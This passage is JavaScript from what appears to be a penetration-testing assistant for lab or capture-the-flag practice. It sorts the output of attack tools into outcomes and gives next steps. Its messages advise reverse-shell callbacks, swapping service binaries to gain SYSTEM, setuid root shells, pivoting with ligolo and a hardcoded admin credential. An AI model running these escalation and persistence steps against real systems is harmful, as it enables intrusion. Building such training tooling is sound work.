    var winAdminMutationCmd = /\b(?:net1?(?:\.exe)?\s+(?:user|localgroup|group)\b[^\r\n;|&]*?\/(?:add|del|delete|active:|expires:|passwordreq:|passwordchg:|comment:)|net1?(?:\.exe)?\s+use\b[^\r\n;|&]*?(?:[A-Za-z]:|\\\\|\/delete\b)|reg(?:\.exe)?\s+(?:save|add|delete)\b|sc(?:\.exe)?\s+config\b|schtasks(?:\.exe)?\s+\/create\b)/i.test(command || text);
    var winAdminStageBlocked = Boolean(isPotatoDryAttempt
      || (pcOut._has_win_admin_stage_failure && pcOut._has_win_admin_stage_failure(text, command, '')));
    var winAdminMutationSuccess = winAdminMutationCmd && !winAdminStageBlocked
      && /\bThe\s+(?:command|operation)\s+completed\s+successfully\.?/i.test(text)
      && !denial && !rejected && !environment && !truncated
      && !/\b(?:System error \d+|ERROR:\s|FAILED\s+\d+:)/i.test(text);
    var bloodyWritableProof = nonAmbientProof.some(function (f) { return f && (f.kind === 'ad.acl_lead' || f.kind === 'ad.gpo_writable'); });
    var isBloodyWritablePartialSuccess = /\bbloodyad\b[\s\S]*\bget\s+writable\b/i.test(command)
      && (/=== \[USER:/i.test(text) || /\bfor\s+__c\s+in\b/i.test(command))
      && /^\s*distinguishedName:/im.test(text)
      && !bloodyWritableProof;
    var exitCode = (typeof opts.exitCode === 'number' && !isNaN(opts.exitCode) && opts.exitCode >= 0) ? opts.exitCode : null;
    var hasCompoundAndChain = /\s&&\s/.test(command);
    var isSmbUploadThenExecChain = /\bnxc\s+smb\b[^\r\n]*--put-file\b[\s\S]*?(?:\s&&\s|\s*;\s*)[\s\S]*?\bnxc\s+smb\b[^\r\n]*\s-[xX]\s/i.test(command);
    var hasExecStageProof = !isSmbUploadThenExecChain
      || (!isAgentConnectMissing && /Executed command via/i.test(text))
      || /Image Name\s+PID|agent\.exe\s+\d+|Agent joined|Starting tunnel|Tunnel started/i.test(text)
      || nonAmbientProof.some(function (f) { return f && /^(?:foothold\.|pivot\.|tunnel\.|loot\.|hash\.|objective\.)/.test(f.kind || ''); });
    var hasDownstreamChainProof = (resultProof && hasExecStageProof) || (substantiveProof && hasExecStageProof) || (done.complete && !done.negative && hasExecStageProof);
    var compoundChainAborted = !!(exitCode !== null && exitCode > 0 && hasCompoundAndChain && !hasDownstreamChainProof);
    var context = snapshot(opts.context || {});
    var outcome = { version: 1, kind: 'unknown', status: 'unresolved', retryable: true, conclusive: false, retireCommand: false, retireMove: false,
      title: 'Output saved; outcome unresolved', summary: 'No supported outcome was recognized. The attempt remains available.',
      detail: 'Review the command, context, and complete output. Unknown output is not a negative finding or a completed move.',
      established: kinds, unresolved: ['Operation completion and unsupported claims remain unproven.'], next: 'review', context: context,
      observations: obs, signals: { authentication: auth, authorizationDenied: denial, rejected: rejected, environment: environment, truncated: truncated, completed: done.complete || winAdminMutationSuccess, negative: done.negative && !winAdminMutationSuccess, parserError: parsedError, exitCode: exitCode } };
    outcome.observed = observedMessages((environment && !nonAmbientProof.length) ? nonAmbientProof : proof, auth);
    if (OBOL.facts && OBOL.facts.fingerprint) outcome.operationKey = OBOL.facts.fingerprint(JSON.stringify([context.attemptKey || '', command.trim().replace(/\s+/g, ' ')]));
    function set(kind, title, summary, detail, status, next, conclusive) {
      outcome.kind = kind; outcome.title = title; outcome.summary = summary; outcome.detail = detail;
      outcome.status = status; outcome.next = next; outcome.conclusive = !!conclusive;
      outcome.retireCommand = !!conclusive; outcome.retryable = !conclusive || kind === 'rejected' || kind === 'authorization-denied';
    }
    var nonEmptyCmdLines = text.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(function (l) { return l && !_PROMPT_ONLY_LINE_RE.test(l); });
    var retireActPre = opts.actionId || (opts.context && opts.context.actionId) || '';
    var isWinTriageStagingOrServer = retireActPre === 'windows-custom-binary-triage' && (
      /(?:ThreadingHTTPServer|impacket-smbserver|Invoke-WebRequest[^\r\n]*-Method\s+Post|\bCopy-Item\b|\bdownload\s+['"]?[A-Za-z]:\\|\bToBase64String\b)/i.test(command)
      || /(?:Serving HTTP(?: receiver)? on |\[\+\]\s*Saved \/tmp\/triage|\bInfo:\s*Download successful|\bStatusCode\s*:\s*200\b|\bImpacket v[\d.]+.*SMBServer|\bincoming connection\b[^\r\n]*\/tmp\/triage)/i.test(text)
    );
    var isBenignTriageAction = retireActPre === 'custom-script-triage' || retireActPre === 'windows-custom-script-triage' || retireActPre === 'linux-root-script-inspect' || (retireActPre === 'windows-custom-binary-triage' && !isWinTriageStagingOrServer) || retireActPre === 'linux-custom-binary-triage';
    if (!done.complete && !denial && !rejected && !environment && !truncated && !resultProof && !substantiveProof && isWinTriageStagingOrServer && nonEmptyCmdLines.length > 0) {
      done = { complete: true, negative: false };
    }
    if (!done.complete && !denial && !rejected && !environment && !truncated && !resultProof && !substantiveProof && (/^\s*(?:strings|ldd|readelf|objdump|nm|ilspycmd|monodis|file|ltrace|strace)\b/i.test(command) || isBenignTriageAction) && nonEmptyCmdLines.length > 0) {
      done = { complete: true, negative: true };
    }
    var omittedOpenDegFacts = facts.filter(function (f) { return supported(f) && f.kind === 'scan.nmap.degraded' && f.value && f.value.reason === 'omitted-with-open-flag'; });
    var omittedOpenHosts = omittedOpenDegFacts.map(function (f) { return /^host:/.test(f.scope || '') ? f.scope.slice(5) : ''; }).filter(Boolean);
    var hasDegradedNmapOnly = facts.some(function (f) { return supported(f) && f.kind === 'scan.nmap.degraded'; })
      && !facts.some(function (f) { return supported(f) && (f.kind === 'ports.open' || f.kind === 'scan.nmap.version'); });
    if (parsedError) set(proof.length ? 'partial' : 'parser-error', proof.length ? 'Some observations recognized; parsing incomplete' : 'Output saved; parser could not interpret it',
      proof.length ? 'Supported observations were retained, but part of the output could not be parsed.' : 'The parser reported an error. No successful or negative conclusion is assumed.',
      'The raw output and parser diagnostics are saved. Keep this attempt available for review or retry.', 'unresolved', 'review', false);
    else if (omittedOpenDegFacts.length > 0) set('partial',
      'Nmap --open hid ' + (omittedOpenHosts.length ? omittedOpenHosts.join(', ') : 'target host') + ' (0 open ports reported)',
      'Because --open suppresses any host with 0 open ports, Nmap printed no port table for ' + (omittedOpenHosts.length ? omittedOpenHosts.join(', ') : 'the omitted target') + ' (high --min-rate can drop packets on VPNs or slow-booting targets).',
      'Re-run a single-host retry scan without --open at --min-rate 1500 on the omitted host so Nmap reports closed/filtered port states or recovers missed ports.', 'unresolved', 'review', false);
    else if (hasDegradedNmapOnly) set('partial', 'Degraded nmap scan: 0 open ports reported',
      'The service scan reported 0 open ports despite closed/filtered rows or previously discovered open ports on this target.',
      'Re-run a full single-host port scan on this target before running targeted -sV service detection.', 'unresolved', 'review', false);
    else if (silentSuidChmodStage) set('partial', 'Privilege-bit state change staged; root execution unverified',
      'The setuid chmod command completed without error, staging a privileged binary.',
      'Execute the staged binary (for example with -p) and verify uid=0/euid=0 to establish root access.', 'unresolved', 'continue', false);
    else if (asyncListenerDispatchStage) set('partial',
      isUserminKeyTriggerTimeout
        ? 'Payload dispatched; 3s CGI read timeout confirms live callback'
        : (isMobileMouseKeystrokeDispatch
          ? 'Desktop keystrokes dispatched (Take The Rose); HTTP fetch and listener shell unverified'
          : 'Callback dispatched; listener session unverified'),
      isUserminKeyTriggerTimeout
        ? 'Usermin authenticated, staged the GnuPG key, and triggered edit_key.cgi. The 3-second HTTP read timeout occurs because the CGI worker stays open holding your live reverse shell.'
        : (isMobileMouseKeystrokeDispatch
          ? '51010_p.py sent Mobile Mouse GUI keystrokes to port 9099, so target execution occurs asynchronously outside this terminal.'
          : 'The trigger command dispatched its callback, while session confirmation lives in your listener terminal.'),
      isMobileMouseKeystrokeDispatch
        ? 'Check Terminal 1 for GET /reverse.exe 200 from the target and your Set Up First listener for the shell, then paste whoami back. If no target GET arrives within ~15s (keystrokes dropped or modal dialog stuck), switch to Method 2 (Manual Reset + Slow 1.5s) or reset the target VM.'
        : 'Switch to your listener terminal (Penelope, rlwrap + nc, nc, or pwncat-cs), run whoami or id once connected, and paste that session output back to confirm access.',
      'unresolved', 'continue', false);
    else if (hasPotatoDetachedOk) set('partial', 'Detached elevated process launched; verification pending',
      'The background child command launched cleanly without piping stdout back to this session.',
      'Run net localgroup administrators (or check your listener) to confirm the result rather than retiring this command.', 'unresolved', 'continue', false);
    else if (isPotatoBlankCallback) set('partial', 'Elevated callback connected, but whoami / user probe returned blank',
      'The listener caught a Windows reverse shell (User: N/A), but whoami printed blank and no NT AUTHORITY\\SYSTEM or admin identity was confirmed. Child .exe programs like whoami.exe often fail silently under nc64 / CreateProcessWithTokenW.',
      'Inside that open session prompt, run cmd.exe built-ins (echo %USERDOMAIN%\\%USERNAME% & dir C:\\Users\\Administrator\\Desktop & type C:\\Users\\Administrator\\Desktop\\proof.txt) to check if you already hold SYSTEM, or rotate to Local Admin - No Listener (hackerman / 1337Hacker!).', 'unresolved', 'continue', false);
    else if (isPromptLengthLimit) set('environment-error', 'Interactive shell readline prompt length limit exceeded (335 chars)',
      'The listener readline wrapper rejected a pasted line longer than 335 characters before the target executed it.',
      'For Penelope on Windows, restart your listener with -U (penelope -U -p <port>) to skip Readline while keeping session logging, toggle raw/plain mode (F12 in Penelope, or plain nc without rlwrap), or split into <= 300-char lines.', 'blocked', 'repair', false);
    else if (isAgentConnectMissing) set('environment-error', 'Ligolo agent process is not running on target',
      'The remote command executed, but tasklist or Get-Process reported no running agent process (INFO: No tasks are running).',
      'Verify C:\\Windows\\Temp\\agent.exe exists (not quarantined), confirm ligolo-proxy is listening on TCP 11601, and launch via detached Win32_Process creation so parent shell teardown does not exit the agent.', 'blocked', 'repair', false);
    else if (facts.some(function (f) { return supported(f) && f.kind === 'blocker.missing_option'; })) {
      set('environment-error', 'Module or tool aborted: missing required options',
        'The command failed before running because required options (such as SRVHOST/SRVPORT or CLI arguments) were omitted.',
        'Retire or rotate this command invocation and use a sibling execution method (or re-run with all required options populated).', 'blocked', 'repair', false);
      outcome.retireCommand = true;
      outcome.retryable = true;
    }
    else if (facts.some(function (f) { return supported(f) && f.kind === 'blocker.callback_refused'; })) {
      set('environment-error', 'Reverse shell callback refused (listener or Ligolo forward not ready)',
        'The remote payload ran, but the callback TCP connection was actively refused at the pivot or Kali listener port.',
        'Confirm your local listener (penelope -U -p <port> or nc) is running on Kali AND add/verify listener_add inside ligolo-ng >> ([Agent : ...] >>) before retrying.', 'blocked', 'repair', false);
    }
    else if (isMobileMousePortRefused) {
      var mmRefPortM = /\b(?:9099|1978)\b/.exec(command + '\n' + text);
      var mmRefPort = mmRefPortM ? mmRefPortM[0] : '9099';
      set('environment-error',
        'Target Mobile Mouse port ' + mmRefPort + ' actively refused connection (Errno 111)',
        'Local staging preflight succeeded, but connecting to target TCP port ' + mmRefPort + ' received Connection refused.',
        'Mobile Mouse runs inside the interactive desktop session rather than as a system service, so if the app exited, the session logged off, or the target VM is mid-reboot/reset, port ' + mmRefPort + ' refuses connections. Check nc -zv <target> ' + mmRefPort + ' (or nmap -Pn -p ' + mmRefPort + ' <target>) and wait ~60s or revert the target VM if ' + mmRefPort + ' stays closed.',
        'blocked', 'repair', false);
      outcome.retireCommand = false;
      outcome.retireMove = false;
      outcome.retryable = true;
    }
    else if (isWinSvcRestartSnag) {
      if (hasWinSvc1053) {
        set('partial',
          'Service executed non-ServiceBase binary (SCM timeout 1053); verify session or admin user',
          'Windows SCM launched the swapped binary and timed out waiting for a ServiceBase control handshake.',
          'Check your listener terminal for a SYSTEM callback first. If no responsive shell stays open (for example Windows Defender/AMSI blocking or session hang), switch to Method 5 (Binary Swap - Add Admin + Reboot) to create a local administrator without PowerShell.',
          'unresolved', 'continue', false);
      } else if (hasWinSvcAccessDenied) {
        set('authorization-denied',
          'Binary swapped on disk, but service stop/start denied (FAILED 5)',
          'The writable service executable was replaced on disk, while SCM refused service control for this user.',
          'Do not overwrite the binary or .bak backup again. Keep your listener running, confirm SeShutdownPrivilege via whoami /priv, and run shutdown /r /t 0 so the Auto-start service launches the swapped binary as SYSTEM on boot.',
          'blocked', 'repair', false);
      } else if (hasWinSvc1062Stopped && !hasWinSvc1056) {
        set('environment-error',
          'Service is already STOPPED (1062); run sc.exe start directly',
          'The target service already finished stopping after the binary swap and is waiting to be started.',
          'Do not re-run Move-Item or overwrite your .bak backup. Run sc.exe start <service> directly while keeping your listener running.',
          'blocked', 'repair', false);
      } else {
        set('environment-error',
          'Service stop pending / restart collided (StartService FAILED 1056)',
          'The service binary was swapped on disk, but sc.exe stop is asynchronous and sc.exe start ran before the old process finished stopping.',
          'Do not re-run the swap or clobber your .bak backup. Poll sc.exe query <service> until STATE shows STOPPED and run sc.exe start <service> (run shutdown /r /t 0 only if it remains locked in RUNNING).',
          'blocked', 'repair', false);
      }
      outcome.retireCommand = false;
      outcome.retireMove = false;
      outcome.retryable = true;
    }
    else if (!hasPositiveAccess && facts.some(function (f) { return supported(f) && f.kind === 'blocker.exploit_script_bug'; })) {
      var isPatchOrSyntaxCrash = /AttributeError:\s*'bytes' object has no attribute 'encode'|SyntaxError:|IndentationError:|51010/i.test(text + '\n' + command);
      set('environment-error',
        isPatchOrSyntaxCrash
          ? 'Exploit script crashed before reaching target (AttributeError / SyntaxError)'
          : 'Exploit script crashed before shell landed (IndexError / KeyError / AttributeError)',
        isPatchOrSyntaxCrash
          ? 'The local Python PoC failed during script compilation or string/bytes handling before sending the payload to the target.'
          : 'The exploit script crashed during HTML or response scraping (for example EDB-50234 scraping edit_key.cgi under Python 3) before completing payload delivery.',
        isPatchOrSyntaxCrash
          ? 'Verify your HTTP staging server is running in Terminal 1, re-copy the updated Step 2 command (which fixes line-41/55 encoding and runs python3 -m py_compile), or switch to the Paced Retry tab.'
          : 'Any verified authentication observed before the crash is preserved. Switch to Method 1 (Zero-Install Curl) or re-copy the auto-patched Method 2 command.',
        'blocked', 'repair', false);
    }
    else if (facts.some(function (f) { return supported(f) && f.kind === 'blocker.pivot_tunnel_down'; })) {
      set('environment-error', 'Pivot tunnel or target host unreachable',
        'Traffic failed to reach the target host across the pivot route (100% packet loss, Destination Net Unreachable, or Errno 111 on a known-open pivot port).',
        'Verify agent.exe is running on the pivot host, confirm session -> 1 -> start is active in ligolo-ng, and re-apply sudo ip route replace <subnet> dev ligolo.', 'blocked', 'repair', false);
    }
    else if (hasJdwpOrJdbFailure) {
      set('environment-error', hasLineAnchoredJdwpError ? 'JDWP debugger exploit failed to invoke Runtime.exec()' : 'jdb failed to hit breakpoint or stage /tmp/rootbash',
        hasLineAnchoredJdwpError
          ? 'The JDWP debugger client did not find a suspended Java thread for Runtime.getRuntime().exec() or timed out waiting for a method event.'
          : 'jdb exited without creating SUID /tmp/rootbash (native-method breakpoint, expression parse error, async eval race, or unhit breakpoint).',
        'Use non-native breakpoints (ServerSocket.accept / Object.wait() / LockSupport.park()), avoid new String[]{} in jdb eval, pause after eval before cont/quit, or retry the Python 3 JDWP payload.', 'blocked', 'repair', false);
      outcome.retireCommand = false;
      outcome.retryable = true;
    }
    else if (facts.some(function (f) { return supported(f) && f.kind === 'blocker.shell_history_expansion'; })) {
      set('environment-error', 'Shell expanded ! history token inside double quotes (bash/zsh)',
        'Interactive bash (histexpand) and Kali zsh (BANG_HIST) expand unescaped ! characters inside double quotes (for example "#!/bin/sh" or "[!]") before execution, aborting with event not found.',
        'Wrap strings containing ! in top-level single quotes (for example printf \'%s\\n\' \'#!/bin/sh\'), use POSIX octal \\041 inside double quotes, or run set +H on its own line first in interactive bash.', 'blocked', 'repair', false);
    }
    else if (isPotatoDryAttempt) set('completed-negative', 'Token impersonation attempt did not yield SYSTEM session',
      'The impersonation binary ran or aborted without establishing an elevated SYSTEM session.',
      'Rotate to an alternate Potato implementation (such as GodPotato) for this Windows build.', 'complete', 'continue', true);
    else if (isDriverLoadDryAttempt) set('completed-negative', 'Driver load or kernel elevation attempt did not succeed',
      'The driver loader or IOCTL elevation step aborted without acquiring SYSTEM privileges (for example due to driver blocklist or DSE policy).',
      'Audit VulnerableDriverBlocklistEnable and privilege state, or rotate to another escalation path.', 'complete', 'continue', true);
    else if (!isMissingTargetCompiler && !hasPanelTokenFail && ((truncated && nonAmbientProof.length) || (!positiveAuthNonOp && mixedAuth) || (!positiveAuthNonOp && environment && !hasTerminalAuthFailure && !isNxcExplicitOpFail && (substantiveProof || auth)))) {
      set('partial', 'Partial or mixed result',
        'Keep each supported observation. The complete operation or some sub-results remain unresolved.',
        'An incomplete capture or mixed result does not exhaust this move. Review the saved output before continuing.', 'unresolved', 'review', false);
      if (retireActEarly === 'linux-enum') {
        outcome.retireCommand = false;
        outcome.retireMove = false;
        outcome.conclusive = false;
      }
    }
    else if ((((opts && opts.actionId === 'flag-hunt-root-linux') || (/(?:^|[\s;|&])find\s+\/root\b/i.test(command) && /(?:proof|root)\.txt/i.test(command)))
        && /\buid=[1-9]\d*\(/.test(text) && !/\b(?:e?uid)=0\(/i.test(text) && !/^\s*root\s*$/im.test(text)
        && !facts.some(function (f) { return supported(f) && f.kind === 'objective.root_flag'; }))) {
      set('authorization-denied', 'Root Flag Sweep Ran Unprivileged (Non-Root Shell)',
        'whoami / id returned a non-root user instead of root (uid=0 / euid=0), so /root/proof.txt could not be read.',
        'Do not wrap the multi-command find /root proof script in -c \x27...\x27 (inner single quotes truncate -c and exit back to your unprivileged prompt). Enter the interactive elevated shell first (for example /tmp/rootbash -p or sudo su -), then run the flag command inside the elevated # prompt.',
        'blocked', 'repair', false);
      outcome.retireCommand = false;
      outcome.retryable = true;
    }
    else if (isDeniedFlagRead) {
      var deniedFlagFile = isRootFlagCmd ? 'proof.txt / root.txt' : 'local.txt / user.txt';
      set('authorization-denied', 'Flag file exists but current shell lacks read permission',
        'The command reached the target host and found ' + deniedFlagFile + ', but the current shell user lacks read permissions on the file (for example 0640 root:root or Administrator-only ACL).',
        'The located flag path stays saved in facts. Escalate privileges via local enumeration and privilege escalation, then return once root or Administrator access lands.',
        'blocked', isRootFlagCmd ? 'repair' : 'alternate-context', true);
      outcome.retireMove = !isRootFlagCmd;
      outcome.retireCommand = !isRootFlagCmd;
      outcome.retryable = true;
    }
    else if (denial && !resultProof && !(positiveAuthNonOp && isMultiNxcSweep) && !(hasTerminalAuthFailure && !auth)) set('authorization-denied', auth ? 'Authentication accepted; operation denied' : 'Operation denied; authentication unproven',
      auth ? 'Authentication remains established for this identity and service. The requested operation was denied.' : 'The output establishes a denial for this operation. It does not independently establish successful authentication.',
      'The denial applies to this host, identity, service, and operation. It does not invalidate the credential everywhere or prove administrative access.', 'blocked', 'alternate-context', true);
    else if (!auth && environment && !isMissingTargetCompiler && !(isExplicitHttpPostAuth && isHttpResp)) set('environment-error', 'Execution or environment problem',
      'The output reports a tool, setup, transport, or account prerequisite problem.',
      'Resolve the reported prerequisite and retry. This output does not establish a negative finding about the underlying investigation.', 'blocked', 'repair', false);
    else if (rejected && !isBloodyWritablePartialSuccess && ((!resultProof && !auth) || isExplicitHttpPostAuth || (hasTerminalAuthFailure && !hasPositiveAuthOrLoot)) && !(isExplicitHttpPostAuth && hasPositiveAuthOrLoot)) set('rejected', 'Authentication rejected for this context',
      'This authentication attempt was rejected. No access was established by this attempt.',
      'Keep the result attached to the specific host, identity, credential, and service. Other contexts remain untested.', 'blocked', 'alternate-context', true);
    else if (environment && !isMissingTargetCompiler && !positiveAuthNonOp) set('environment-error', 'Execution or environment problem',
      'The output reports a tool, setup, transport, or account prerequisite problem.',
      'Resolve the reported prerequisite and retry. This output does not establish a negative finding about the underlying investigation.', 'blocked', 'repair', false);
    else if (compoundChainAborted) {
      if (proof.length > 0) set('partial', 'Compound && command exited with code ' + exitCode + ' before completing',
        'Stage 1 produced partial observations, but the shell exited with code ' + exitCode + ' before downstream && stages completed.',
        'The command exited with code ' + exitCode + ' before completing its && chain. Check whether the staged action landed and run the remaining step directly.', 'unresolved', 'repair', false);
      else set('environment-error', 'Compound && command exited with code ' + exitCode + ' mid-chain',
        'The shell exited with code ' + exitCode + ' before completing its && chain (with no recognized error text).',
        'The command exited with code ' + exitCode + ' before completing its && chain. Review the first sub-command and retry.', 'blocked', 'repair', false);
    }
    else if (winAdminMutationSuccess) set('success', 'Administrative state change confirmed',
      'The Windows administrative command reported successful completion.',
      'Only the requested administrative state change is confirmed by this output; verify downstream capability where applicable.', 'complete', 'continue', true);
    else if ((busyboxWgetSuccess || curlJsonSuccess || npmInstallSuccess) && !nonAmbientProof.length) set('success', npmInstallSuccess ? 'Package installation completed' : 'HTTP transfer or JSON response completed',
      npmInstallSuccess ? 'The package installation completed and printed its dependency tree without fatal errors.' : 'The transfer or structured JSON HTTP response completed without error.',
      npmInstallSuccess ? 'Review installed packages or scripts for follow-on execution paths.' : 'Review any downloaded artifact or JSON payload fields for follow-on parameters or credentials.', 'complete', 'continue', true);
    else if (_isDavtestAllFail(command, text) && !nonAmbientProof.some(function (f) { return f && f.kind === 'web.upload_confirmed'; })) set('completed-negative', 'Operation completed; WebDAV write tests failed',
      'DAVTest completed and all tested file upload types failed.',
      'WebDAV connection succeeded, but arbitrary file upload was rejected for all tested extensions in this directory.', 'complete', 'continue', true);
    else if (/\bbloodyad\b[\s\S]*\bget\s+writable\b/i.test(command) && (done.complete || isBloodyWritablePartialSuccess) && !bloodyWritableProof) set('completed-negative', 'Operation completed; no abusable writable objects',
      'bloodyAD get writable completed without finding abusable writable objects for this principal.',
      'The negative result is limited to this identity and domain. Other enumeration or escalation paths remain available.', 'complete', 'continue', true);
    else if (done.negative && /(?:local|user|proof|root)\.txt|\*local\*|\*user\*|\*proof\*|\*root\*/i.test(command) && !facts.some(function (f) { return supported(f) && /^objective\./.test(f.kind || ''); })) set('completed-negative', 'Flag search completed; no readable flag found for this identity',
      'The flag search completed without finding a readable flag file in the searched locations for the current user.',
      'The flag may reside in another user profile or require higher privileges. Continue with enumeration, credential harvesting, or privilege escalation.', 'complete', 'continue', true);
    else if (isMssqlNoSysadminExecNoop) set('completed-negative', 'Authenticated to MSSQL without sysadmin privileges',
      'Authenticated to MSSQL without sysadmin privileges - OS command execution requires sysadmin or IMPERSONATE rights.',
      'MSSQL login succeeded, but the account lacks sysadmin privileges needed to execute OS commands via xp_cmdshell.', 'complete', 'continue', true);
    else if (isMssqlPrivNoEscalation) set('completed-negative', 'Authenticated to MSSQL; no sysadmin or IMPERSONATE paths found',
      'Authenticated to MSSQL without sysadmin privileges and mssql_priv found no impersonation or privilege escalation paths.',
      'MSSQL login succeeded, but no sysadmin role or IMPERSONATE privilege escalation path is available for this identity.', 'complete', 'continue', true);
    else if (isMssqlNoLinkedServers) set('completed-negative', 'Authenticated to MSSQL; no linked servers configured',
      'The sys.servers / enum_links query returned no remote linked servers for this identity.',
      'MSSQL login succeeded, but no trusted linked-server pivot exists on this instance.', 'complete', 'continue', true);
    else if (isMissingTargetCompiler) set('completed-negative', 'Target lacks local C compiler (gcc/cc)',
      'The target host has no C compiler (gcc or cc) installed, so on-host compilation failed.',
      'Local compilation is unavailable on this target. Switch to a pre-compiled Kali method (Base64 or HTTP staging).', 'complete', 'continue', true);
    else if (done.negative && !resultProof && !substantiveProof) set('completed-negative', 'Operation completed; no matching results',
      'The supported output family explicitly reports a completed negative result for this operation.',
      'The negative result is limited to this query, endpoint, identity, and service. Other contexts remain available.', 'complete', 'continue', true);
    else if (helpUsagePrinted && !substantiveProof && !truncated) set('completed', 'Tool completion recognized; objective unresolved',
      'The tool reported completion, but no supported positive or negative finding was extracted.',
      'Keep the evidence and review the operation. Tool completion alone does not prove the investigation was answered.', 'unresolved', 'review', false);
    else if (proof.length) {
      var conclusive = done.complete || substantiveProof || (auth && !operation) || /\b(?:id|whoami)\b/.test(command) && kinds.some(function (k) { return /^(?:access\.|foothold\.|host\.user)/.test(k); });
      if (operation && !resultProof && !done.complete) set('partial', 'Authentication observed; operation result unresolved',
        'The service authentication was recognized, but the requested enumeration or operation has no supported completion result.',
        'Authentication is retained. Keep this operation available until its own output establishes a result.', 'unresolved', 'review', false);
      else set('success', 'Supported observations recognized',
        auth ? 'Authentication is established for the recorded host, identity, credential, and service only.' : 'The output supports the recorded observations.',
        auth ? 'Authentication alone does not establish an interactive shell, administrative rights, or access to other services.' : 'Only the listed observations are established. Unreported capabilities remain unproven.', conclusive ? 'complete' : 'observed', 'continue', conclusive);
      if (outcome.kind === 'success' && !winAdminMutationSuccess && alreadyKnown(facts, opts.previousFacts)) {
        outcome.originalKind = 'success'; outcome.kind = 'duplicate'; outcome.title = 'Supported result confirmed again';
        outcome.summary = 'This output confirms observations already recorded. Zero newly added facts does not mean the operation failed.';
      }
    } else if (done.complete && !truncated) {
      if (/\bbloodyad\b[\s\S]*\bget\s+writable\b/i.test(command) && !proof.length) {
        set('completed-negative', 'Operation completed; no abusable writable objects',
          'bloodyAD get writable completed without finding abusable writable objects for this principal.',
          'The negative result is limited to this identity and domain. Other enumeration or escalation paths remain available.', 'complete', 'continue', true);
      } else {
        set('completed', 'Tool completion recognized; objective unresolved',
          'The tool reported completion, but no supported positive or negative finding was extracted.',
          'Keep the evidence and review the operation. Tool completion alone does not prove the investigation was answered.', 'unresolved', 'review', false);
      }
    }
    if (truncated && !proof.length && !parsedError) {
      outcome.kind = 'unknown'; outcome.status = 'unresolved'; outcome.conclusive = false; outcome.retireCommand = false; outcome.retryable = true;
      outcome.title = 'Truncated output; outcome unresolved'; outcome.summary = 'No supported observation was recognized in this incomplete capture.';
      outcome.detail = 'The raw output is saved. Recover the complete output before drawing a positive or negative conclusion.'; outcome.next = 'review';
    }
    var retireActId = opts.actionId || (opts.context && opts.context.actionId) || '';
    var targetScope = (opts.context && opts.context.target) ? ('host:' + opts.context.target) : '';
    function _scopedPrior(kind) {
      return prevArr.filter(function (pf) {
        if (!supported(pf) || pf.kind !== kind) return false;
        if (targetScope && pf.scope && /^host:/.test(pf.scope) && pf.scope !== 'host:target' && pf.scope !== targetScope) return false;
        return true;
      });
    }
    if ((outcome.kind === 'completed-negative' || outcome.kind === 'authorization-denied') && outcome.retireCommand && !resultProof && !substantiveProof) {
      if (retireActId === 'alwaysinstallelevated' && outcome.kind === 'completed-negative') {
        outcome.retireMove = true;
      } else if ((retireActId === 'sudo-abuse' || retireActId === 'sudo-third-party-automation' || /\bsudo\s+-l\b/i.test(command)) && (outcome.kind === 'completed-negative' || outcome.kind === 'authorization-denied') && (/\b(?:may not run sudo|not allowed to run sudo|is not allowed to execute|is not in the sudoers file|Operation not permitted|Permission denied)\b/i.test(text) || outcome.kind === 'completed-negative')) {
        outcome.retireMove = true;
      } else if ((retireActId === 'doas-abuse' || retireActId === 'seloaddriver-abuse' || retireActId === 'systemd-timer-abuse') && (outcome.kind === 'completed-negative' || outcome.kind === 'authorization-denied')) {
        outcome.retireMove = true;
      } else if ((retireActId === 'unquoted-service-path' || retireActId === 'windows-schtask-abuse' || retireActId === 'cron-abuse') && outcome.kind === 'completed-negative') {
        outcome.retireMove = true;
      } else if (retireActId === 'custom-script-triage' || retireActId === 'windows-custom-script-triage' || retireActId === 'linux-root-script-inspect') {
        var csFacts = _scopedPrior('privesc.writable_script').concat(_scopedPrior('privesc.suspicious_script')).concat(_scopedPrior('privesc.root_scheduled_script'));
        var csCount = 0;
        csFacts.forEach(function (f) {
          if (f.value && Array.isArray(f.value.candidates)) csCount += f.value.candidates.length;
          else if (f.value && Array.isArray(f.value.scripts)) csCount += f.value.scripts.length;
          else csCount += 1;
        });
        if (csCount <= 1) outcome.retireMove = true;
      } else if (retireActId === 'weak-service-permissions') {
        var hasPriorWritableBin = _scopedPrior('privesc.writable_service_binary').length > 0 || _scopedPrior('privesc.weak_service_permission').some(function (f) { return f.value && f.value.binary_writable; });
        var weakSvcs = _scopedPrior('privesc.weak_service_permission');
        if (/\baccesschk(?:64)?(?:\.exe)?\b[^\r\n]*\s\*\s*$/i.test(command) && /\bError:\s*No matching objects found\b/i.test(text)) {
          outcome.retireMove = true;
        } else if ((outcome.kind === 'authorization-denied' || outcome.kind === 'completed-negative') && !hasPriorWritableBin && weakSvcs.length <= 1) {
          outcome.retireMove = true;
        }
      } else if (retireActId === 'windows-custom-binary-triage' || retireActId === 'linux-custom-binary-triage') {
        var isIntermediateLinuxElfProbe = retireActId === 'linux-custom-binary-triage'
          && outcome.kind === 'completed-negative'
          && /^\s*(?:file|ls|stat|ldd|readelf)\b/i.test(command)
          && !/\b(?:strings|ltrace|strace|objdump|nm)\b/i.test(command);
        var isWinTriageKeepOpen = retireActId === 'windows-custom-binary-triage' && (
          isWinTriageStagingOrServer
          || isLocalTriageMissingBin
          || /\bThe token '(?:&&|\|\|)' is not a valid statement separator/i.test(text)
          || /\[\+\]\s*(?:No Win32_Service|PE Type:)/i.test(text)
          || (/^\s*(?:icacls|powershell)\b/i.test(command) && /(?:NT AUTHORITY|BUILTIN\\|Users\\|AllAccess)/i.test(text) && !/\bBUILTIN\\Users:[^\r\n]*\((?:I|OI|CI)\)*\((?:R|RX)\)/i.test(text))
        );
        if (!isIntermediateLinuxElfProbe && !isWinTriageKeepOpen) {
          var cbFacts = _scopedPrior('privesc.custom_binary');
          var cbCount = 0;
          cbFacts.forEach(function (f) { cbCount += (f.value && Array.isArray(f.value.candidates)) ? f.value.candidates.length : 1; });
          if (cbCount <= 1) outcome.retireMove = true;
        }
      } else if (retireActId === 'suid-gtfobins' && outcome.kind === 'authorization-denied') {
        var suidCount = 0;
        _scopedPrior('privesc.suid_candidate').concat(_scopedPrior('privesc.suid')).forEach(function (f) {
          suidCount += (f.value && Array.isArray(f.value.paths)) ? f.value.paths.length : 1;
        });
        if (suidCount <= 1) outcome.retireMove = true;
      } else if (retireActId === 'sebackup-serestore-abuse' && outcome.kind === 'authorization-denied') {
